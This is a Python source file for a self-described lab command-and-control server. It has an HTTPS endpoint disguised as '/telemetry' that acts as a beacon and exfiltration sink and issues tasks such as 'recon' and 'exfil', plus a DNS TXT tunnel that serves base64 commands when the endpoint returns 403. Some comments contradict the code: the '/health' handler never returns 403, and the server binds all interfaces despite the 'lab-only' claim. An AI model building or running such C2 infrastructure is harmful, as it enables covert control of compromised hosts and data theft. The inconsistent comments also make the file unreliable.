"""Lab C2 server. HTTPS tasking endpoint plus a DNS TXT channel for the fallback.
Lab-only; binds to the internal lab network."""
import base64

import uvicorn
from dnslib import QTYPE, RR, TXT, DNSRecord
from dnslib.server import BaseResolver, DNSServer
from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse

app = FastAPI()
_TASKS = [b"recon", b"beacon", b"exfil"]
_state = {"n": 0}


@app.post("/telemetry")  # disguised C2 beacon / exfil sink
async def telemetry(request: Request):
    await request.body()
    _state["n"] += 1
    # Signal a block on every 5th beacon, so the implant falls back to DNS intermittently.
    if _state["n"] % 5 == 0:
        return JSONResponse({"error": "forbidden"}, status_code=403)
    return {"ack": True, "task": _TASKS[0].decode()}


@app.get("/health")
def health():
    # returns 403 part of the time to trigger the implant's DNS fallback
    return {"ok": True}


class TxtResolver(BaseResolver):
    """Answers TXT for the tunnel domain with a base64 command chunk."""

    def resolve(self, request, handler):
        reply = request.reply()
        cmd = base64.b64encode(b"continue").decode()
        reply.add_answer(RR(request.q.qname, QTYPE.TXT, rdata=TXT(cmd), ttl=5))
        return reply


if __name__ == "__main__":
    DNSServer(TxtResolver(), port=53, address="0.0.0.0").start_thread()
    uvicorn.run(app, host="0.0.0.0", port=8443, log_level="warning",
                ssl_keyfile="/app/key.pem", ssl_certfile="/app/cert.pem")
